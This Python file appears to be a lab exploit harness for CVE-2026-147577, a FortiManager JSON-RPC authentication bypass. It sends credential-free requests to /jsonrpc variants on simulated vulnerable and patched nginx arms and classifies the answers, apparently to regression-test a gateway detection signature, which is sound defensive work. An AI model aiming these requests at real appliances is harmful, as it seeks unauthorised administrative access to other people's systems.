#!/usr/bin/env python3
r"""CVE-2026-147577 harness: send the entry's own fixtures at a victim and report who answered what.

One set of bytes, three consumers
---------------------------------
This file is the only place the CVE's requests are turned into HTTP. `lab/fortinet-147577/gw-ab.py`
imports it (the way lab/f5-145717/gw-ab.py imports its poc.py "so the harness and the A/B classify
identically"), `bin/exploit-regress.py` looks for the file pair it writes, and
`bin/exploit-upstream.py` publishes the verdict line it prints. Anything the ledger claims has to be
reproducible by running this file, which is the skill's rule ("the evidence is a session an export can
ship") turned into code.

Two rules decide what gets sent, and both exist because a run produced a wrong verdict without one:

1. **The requests come from the store, not from a list in this file.** `store_probes()` reads
   `controller/signatures/signatures.yaml`, takes every variant's `match.method` and every URI in
   `tests.positive` *and* `tests.negative`, and sends all of them (63030: "a signature is only tested
   when the requests it must not match are also on the wire"). A fixture list kept here as well would
   drift from the entry the moment the entry changed - which is the 142748 correction-4 failure, "a
   count taken from a simulation instead of from the recorded request set".
2. **The expected answer comes from the vhost that was built**, not from an expectation written here.
   `vhost(arm)` parses `lab/fortinet-147577/conf.d/<arm>.conf` into path -> (status, body) - the same
   file the running container was built from, whose sha256 `provision.sh` prints - so a proxied
   response is *compared* to the origin's answer instead of being described as one. A row whose bytes
   match the route table proves the request reached the victim; a row that does not is either a gateway
   answer or a bug, and the class column says which.

What the two arms prove, in the words bin/exploit-regress.py checks
-------------------------------------------------------------------
    check-vuln.txt / exploit-direct-vuln.txt        POST /jsonrpc with no cookie is answered
                                                    `{"id":1,...,"session":"y5I9dOaJ..."}` - 200, i.e.
                                                    the appliance answered an administrative call from
                                                    a caller with no credentials: EXPLOITED.
    check-patched.txt / exploit-direct-patched.txt  the same request is answered 401 with
                                                    `{"code":-20,"message":"Authentication failed"}`:
                                                    NOT-EXPLOITABLE, and every other route on the same
                                                    container still answers, so the 401 is the fix and
                                                    not a dead victim (the benign-control rule).
Those two files are the pair the ledger needs for `status: blocked`; the A/B (`gw-ab.py`) is the
second pair - the same requests through the gateway with the rule and without it.

Usage:
    ./poc.py --target http://10.20.0.226:8132 --arm vuln   --out <run dir>   # writes check-vuln.txt
    ./poc.py --target http://10.20.0.226:8132 --arm vuln   --out <run dir> --exploit-only
    ./poc.py --target http://10.20.0.226:8133 --arm patched --out <run dir>
    ./poc.py --self-test                    # classifier + route table, no network
    ./poc.py --list-probes                  # what it would send, from the store
"""

import argparse
import hashlib
import json
import os
import re
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO_ROOT = os.path.dirname(os.path.dirname(HERE))
STORE = os.path.join(REPO_ROOT, "controller", "signatures", "signatures.yaml")
CONF = os.path.join(HERE, "conf.d", "%s.conf")
CVE = "CVE-2026-147577"
ARMS = ("vuln", "patched")

# The vhost's own answer, parsed out of the generated config rather than repeated here.
LOCATION = re.compile(rb"""location = "([^"]+)" \{(.*?)\n        \}""", re.S)
RETURN = re.compile(rb"return (\d+) '([^']*)';")
CATCHALL = re.compile(rb"\n        location / \{(.*?)\n        \}", re.S)


def entry(path=STORE, cve=CVE):
    import yaml
    with open(path) as handle:
        store = yaml.safe_load(handle.read())
    return next(e for e in store["signatures"] if e["id"] == cve)


def vhost(arm):
    """{path: (status, body)} for one arm's generated nginx config, plus the `location /` catch-all."""
    with open(CONF % arm, "rb") as handle:
        text = handle.read()
    routes = {}
    for match in LOCATION.finditer(text):
        path, block = match.group(1).decode(), match.group(2)
        returned = RETURN.search(block)
        if returned is None:                              # a location with no `return` cannot be checked
            continue
        routes[path] = (int(returned.group(1)), returned.group(2))
    catch = CATCHALL.search(text)
    if catch is not None:
        returned = RETURN.search(catch.group(1))
        if returned is not None:
            routes["<catch-all>"] = (int(returned.group(1)), returned.group(2))
    return routes


def expected(arm, target, routes=None):
    """The answer the built vhost gives for this target: exact location, else the catch-all."""
    routes = routes if routes is not None else vhost(arm)
    if target in routes:
        return routes[target]
    return routes.get("<catch-all>")


def store_probes(path=STORE, cve=CVE):
    """Every fixture the entry declares, as the requests it declares them for.

    A fixture is sent with each method the variant's own `match.method` lists, because that is the
    only place the entry states which verbs the variant is about: `jsonrpc_post` declares POST (the
    method Fortinet's API implements and the published rule asks for) and `jsonrpc_get` declares
    GET/HEAD. The vhost cannot branch on the `Cookie:` header (lab/fortinet-147577/build-vhost.py
    explains why: the arms answer every request at a route the same way), so no probe carries a
    cookie - the CVE's request is by definition the credential-free one, which is also exactly the
    shape Sable Research's rule singles out.
    """
    e = entry(path, cve)
    probes = []
    for variant in e["variants"]:
        methods = (variant.get("match", {}) or {}).get("method") or ["GET"]
        tests = variant.get("tests", {}) or {}
        for group, key in (("positive", "positive"), ("negative", "negative")):
            for target in tests.get(key, []):
                for method in methods:
                    probes.append({"variant": variant["name"], "group": group, "method": method,
                                   "target": target, "body": None, "cookie": None})
    # The benign control, named explicitly the way dotnet-142748's A/B carries it: `GET /` is the
    # request that must never be touched by this rule. It is also a fixture of jsonrpc_post, so this
    # adds one duplicate row on purpose - the question "did the rule break normal traffic" has to be
    # answerable from the run whatever the store's fixture lists say next month.
    probes.append({"variant": "benign_control", "group": "control", "method": "GET",
                   "target": "/", "body": None, "cookie": None})
    return probes


def source_for(index):
    """A fresh source address per probe, and only ever a valid one.

    A gateway answers a quarantined source from its map (`on_quarantined = "inline"`,
    `map_memo_ttl = 300`), so a reused address measures the map and not the rule
    (lab/dotnet-142748/gw-ab.py, and lab/spse-130196's for the same reason). lab/f5-145717/gw-ab.py
    once built the string `127.0.2.1.2` - five octets, from formatting two indices into a three-octet
    template (friction 106) - so the arithmetic lives here now, and `probe()` only binds it when the
    target is actually on loopback (curl cannot source-bind a loopback address for a remote target).
    """
    return "127.%d.%d.%d" % (2 + index // 65000, (index // 250) % 256, index % 250 + 2)


def probe(base, target, method="GET", host_header=None, headers=None, body=None, cookie=None,
          source=None):
    """One request, and everything about its answer: status, byte count, body sha256, headers, verb.

    `--path-as-is` because curl normalises `/jsonrpc/../json` and the entry's whole claim is about a
    spelling; two `-o`/`-D` files instead of `-D -` so headers and body are not one stream (the way
    bin/lab-session.py avoids it); `-w %{json}` for the metrics, including the HTTP version the
    response came back on, because lab/iis-145705/gw-ab.py had to add that column after a run printed
    rows whose protocol was inferred instead of measured.
    """
    import tempfile
    url = (base if base.startswith("http") else "http://%s" % base) + target
    with tempfile.TemporaryDirectory() as workdir:
        body_path = os.path.join(workdir, "body")
        header_path = os.path.join(workdir, "headers")
        argv = ["curl", "-sS", "--path-as-is", "-o", body_path, "-D", header_path,
                "-w", "%{json}", "--max-time", "20"]
        if source and ("//127." in base or "//localhost" in base):
            argv += ["--interface", source]
        if host_header:
            argv += ["-H", "Host: %s" % host_header]
        for name, value in (headers or {}).items():
            argv += ["-H", "%s: %s" % (name, value)]
        if cookie:
            argv += ["-H", "Cookie: %s" % cookie]
        if method != "GET":
            argv += ["-X", method]
        if body:
            argv += ["--data-binary", body]
        argv.append(url)
        completed = subprocess.run(argv, capture_output=True)
        try:
            with open(body_path, "rb") as handle:
                body_bytes = handle.read()
        except OSError:
            body_bytes = b""
        try:
            with open(header_path) as handle:
                raw_headers = handle.read()
        except OSError:
            raw_headers = ""
        metrics_blob = completed.stdout.decode("utf-8", "replace").strip()
        error = completed.stderr.decode("utf-8", "replace").strip()
    # curl can print more than one header block (a 100-continue, or a redirect chain); the last one is
    # the answer to the request that was sent, and a probe that never got an answer has no blocks at
    # all - binding `lines` before using it is the friction-104 fix (a missing file killed the run).
    blocks = [b for b in raw_headers.replace("\r\n", "\n").split("\n\n") if b.strip()]
    parsed, status, lines = {}, 0, []
    for block in blocks:
        lines = block.splitlines()
        parsed = {}
        for line in lines[1:]:
            name, sep, value = line.partition(":")
            if sep:
                parsed[name.strip().lower()] = value.strip()
    if lines:
        match = re.match(r"HTTP/[0-9.]+\s+(\d{3})", lines[0])
        status = int(match.group(1)) if match else 0
    try:
        metrics = json.loads(metrics_blob) if metrics_blob else {}
    except ValueError:
        metrics = {}
    return {"method": method, "path": target, "status": status or int(metrics.get("http_code") or 0),
            "http_version": metrics.get("http_version") or (lines[0].split()[0] if lines else ""),
            "bytes": len(body_bytes), "sha256": hashlib.sha256(body_bytes).hexdigest(),
            "body": body_bytes, "headers": parsed, "error": error or None}


SESSION = re.compile(rb'"session":"([^"]{8})')
AUTHFAIL = re.compile(rb'"code":(-?\d+),"message":"([A-Za-z ]+)"')
VERSION = re.compile(rb"X-FortiManager-Version: ([0-9.]+)", re.I)


def classify(result, expected_pair=None):
    """Who answered, and with what - one string, the same in the terminal, the A/B report, the ledger.

    Ordered by what the answer proves, not by how often it occurs:

    `gateway-inline(<profile;drip_ms;n>)`
        the gateway answered without asking the origin. The class quotes the value of
        `X-Fleet-Filter-Deception` (`gateway/src/deception.rs:306`: profile, planned duration, piece
        count) or `X-Fleet-Filter: gateway`, so the row carries the gateway's own verdict instead of
        this file asserting one.
    `bypass-session(y5I9dOaJ)` / `auth-required(-20)`
        the vulnerable arm answered an administrative call with a session (the bypass), or the fixed
        arm refused it. Both are read out of the JSON body, so the same function classifies both arms
        and the difference between them is a string comparison.
    `console-page(<sha8>)` / `cloud-login-session(/cl0oZgKn)` / `not-found(-1)`
        the other three routes the vhost serves: the GUI (the benign control), the Cloud login path,
        and the paths the entry's regex rejects.
    `other(<status>)`
        anything else, which is a bug worth finding rather than a row to hide.
    """
    headers, body, status = result["headers"], result["body"], result["status"]
    lowered = {k.lower(): v for k, v in headers.items()}
    if "x-fleet-filter-deception" in lowered:
        return "gateway-inline(%s)" % lowered["x-fleet-filter-deception"]
    if lowered.get("x-fleet-filter") == "gateway":
        return "gateway-inline(%s)" % lowered.get("x-fleet-filter")
    if not body:
        # A HEAD answer (or a 204/304): the status line is the whole response, so the class says so
        # instead of inventing a body class the verb cannot have.
        return "header-only(%d)" % status
    if b'"session":"' in body and result["path"] != "/p/forticloud_jsonrpc_login/":
        found = SESSION.search(body)
        return "bypass-session(%s)" % (found.group(1).decode() if found else "?")
    if b"Authentication failed" in body:
        found = AUTHFAIL.search(body)
        return "auth-required(%s)" % (found.group(1).decode() if found else "?")
    if b"forticloud_jsonrpc_login" in body or result["path"] == "/p/forticloud_jsonrpc_login/":
        found = SESSION.search(body)
        return "cloud-login-session(%s)" % (found.group(1).decode() if found else "?")
    if b"<!DOCTYPE html>" in body:
        return "console-page(%s)" % result["sha256"][:8]
    if status == 404:
        return "not-found(-1)"
    if expected_pair is not None and body == expected_pair[1]:
        return "origin-%d" % status
    return "other(%d)" % status


def answer_matches(result, expected_pair):
    """Did the origin answer with the bytes the built config documents for this route?

    A HEAD answer has no body by definition (curl records 0 bytes), so for HEAD the status is the
    whole comparison; for anything else the bytes have to be equal. lab/iis-145705/gw-ab.py added the
    HTTP-version column after a run whose protocol was inferred; this is the same class of bug on the
    body side - a HEAD row of a route the vhost serves with 180 bytes is not a mismatch.
    """
    if expected_pair is None:
        return False
    if result["status"] != expected_pair[0]:
        return False
    return result["method"] == "HEAD" or result["body"] == expected_pair[1]


def row(result, expected_pair=None):
    """One matrix line - the lab/f5-145717 format, plus the verb and the HTTP version.

    `[NOT-THE-VHOST-ANSWER]` is appended when a proxied response is not the answer the built config
    says that route returns. A gateway-inline answer is exempt (its body is the deception profile's,
    which the class column already names), so the marker only ever appears on a row that is genuinely
    inconsistent - the kind of thing a reviewer finds and an author should not have to.
    """
    kind = classify(result, expected_pair)
    mismatch = ""
    if (not kind.startswith("gateway-inline") and expected_pair is not None
            and not answer_matches(result, expected_pair)):
        mismatch = " [NOT-THE-VHOST-ANSWER]"
    return "%-6s %-32s %3d %7dB %s %s %s%s" % (
        result["method"], result["path"], result["status"], result["bytes"],
        result["http_version"] or "-", result["sha256"][:16], kind, mismatch)


def verdict(rows, arm):
    """The tier-1 answer for one arm, in the two words bin/exploit-regress.py reads.

    Both arms are measured the same way - every fixture the entry calls positive must come back as
    exactly the bytes this arm's own config documents - and the words differ because the documented
    bytes differ: on the vulnerable arm those bytes are the bypass answer (`{"id":1,...,"session":
    "y5I9dOaJ..."}`, an administrative call answered for a caller with no credentials), on the fixed
    arm they are the refusal (`{"code":-20,"message":"Authentication failed"}`). A mixed result is
    neither and says so with the counts rather than picking a word.
    """
    positives = [r for r in rows if r["group"] == "positive" and r["variant"] != "benign_control"]
    if not positives:
        return "NO-FIXTURES", 0, 0
    routes = vhost(arm)
    hit = [r for r in positives if answer_matches(r, expected(arm, r["path"], routes))]
    return (("EXPLOITED" if arm == "vuln" else "NOT-EXPLOITABLE") if len(hit) == len(positives)
            else "INCONCLUSIVE"), len(hit), len(positives)


def run(target, arm, out=None, only_exploit=False, source_start=0):
    """Send the fixture set to one target and write the report; returns the rows."""
    routes = vhost(arm)
    probes = store_probes()
    if only_exploit:
        probes = [p for p in probes if p["group"] == "positive"]
    lines, rows = [], []
    for index, spec in enumerate(probes, start=source_start):
        host_header = target.split("://", 1)[1].split("/")[0]
        result = probe(target, spec["target"], spec["method"], host_header=host_header,
                       body=spec["body"], cookie=spec["cookie"],
                       source=source_for(index) if target.startswith("http://127.") else None)
        result["variant"] = spec["variant"]
        result["group"] = spec["group"]
        rows.append(result)
        line = row(result, expected(arm, spec["target"], routes))
        lines.append("%s  %s/%s" % (line, spec["variant"], spec["group"]))
    title = "check" if not only_exploit else "exploit-direct"
    command = "%s %s --target %s --arm %s%s" % (
        sys.executable, os.path.relpath(__file__, REPO_ROOT), target, arm,
        " --exploit-only" if only_exploit else "")
    text = "%s %s (%s arm = FortiManager %s) against %s\ncommand: %s\n\n%s\n" % (
        CVE, title, arm, {"vuln": "7.6.8", "patched": "7.6.9"}[arm], target, command,
        "\n".join(lines))
    if not only_exploit:
        census = {}
        for r in rows:
            census[classify(r)] = census.get(classify(r), 0) + 1
        text += "\nanswer census: %s\n" % json.dumps(dict(sorted(census.items())), indent=1)
    else:
        word, hit, total = verdict(rows, arm)
        text += "\nverdict: %s (%d/%d positive fixtures classified as the %s answer)\n" % (
            word, hit, total, "bypass" if arm == "vuln" else "refusal")
    if out:
        name = "%s-%s.txt" % (title, arm)
        os.makedirs(out, exist_ok=True)
        with open(os.path.join(out, name), "w") as handle:
            handle.write(text)
    return rows, text


def self_test():
    """No network: the classifier against the answers the vhost actually contains.

    The equivalent of lab/iis-145705's `app/iis_httpsys.py --self-test`, and it exists for the same
    reason: lab/iis-145705's four direct-response files had been recorded before poc.py grew its
    verdict print, and the ledger quoted a verdict the harness could not have produced. Here the
    classifier is checked against the built config before any request is sent, so a class string that
    no longer matches the vhost fails on the laptop rather than in the review.
    """
    problems = []
    for arm in ARMS:
        routes = vhost(arm)
        for path, (status, body) in routes.items():
            if path == "<catch-all>":
                continue
            fake = {"method": "GET", "path": path, "status": status, "bytes": len(body),
                    "sha256": hashlib.sha256(body).hexdigest(), "body": body, "headers": {},
                    "http_version": "HTTP/1.1", "error": None}
            kind = classify(fake, (status, body))
            if path in ("/jsonrpc", "/JSONRPC", "/JsonRpc", "/jsonrpc/", "/jsonrpc.bak"):
                want = "bypass-session" if arm == "vuln" else "auth-required"
            elif path == "/p/forticloud_jsonrpc_login/":
                want = "cloud-login-session"
            else:
                want = "console-page" if status == 200 else "not-found"
            if not kind.startswith(want):
                problems.append("%s %s: classified %r, expected %r" % (arm, path, kind, want))
    # Every fixture the entry declares must be answerable by the built vhost (the same check
    # build-vhost.py --check makes, restated here so `poc.py --self-test` alone catches a stale conf.d).
    for variant in entry()["variants"]:
        tests = variant.get("tests", {}) or {}
        for arm in ARMS:
            routes = vhost(arm)
            for fixture in list(tests.get("positive", [])) + list(tests.get("negative", [])):
                if fixture not in routes and fixture != "/":
                    problems.append("%s %s: fixture %s has no route in conf.d/%s.conf"
                                    % (variant["name"], arm, fixture, arm))
    for problem in problems:
        print("FAIL %s" % problem)
    print("%s: %d route(s) classified, %d problem(s)"
          % ("self-test OK" if not problems else "self-test FAILED",
             sum(len(vhost(a)) for a in ARMS), len(problems)))
    return 0 if not problems else 1


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    parser = argparse.ArgumentParser(description="CVE-2026-147577 exploit harness")
    parser.add_argument("--target", help="http://host:port of the victim to probe")
    parser.add_argument("--arm", choices=ARMS, help="which arm the target is (names the output file)")
    parser.add_argument("--out", default=None, help="run directory to write check-*.txt into")
    parser.add_argument("--exploit-only", action="store_true",
                        help="only the positive fixtures, and print the verdict (exploit-direct-*.txt)")
    parser.add_argument("--self-test", action="store_true")
    parser.add_argument("--list-probes", action="store_true")
    args = parser.parse_args(argv)

    if args.self_test:
        return self_test()
    if args.list_probes:
        print(json.dumps(store_probes(), indent=1))
        return 0
    if not args.target or not args.arm:
        parser.error("--target and --arm are required (or use --self-test / --list-probes)")
    rows, text = run(args.target, args.arm, out=args.out, only_exploit=args.exploit_only)
    print(text)
    return 0


if __name__ == "__main__":
    sys.exit(main())
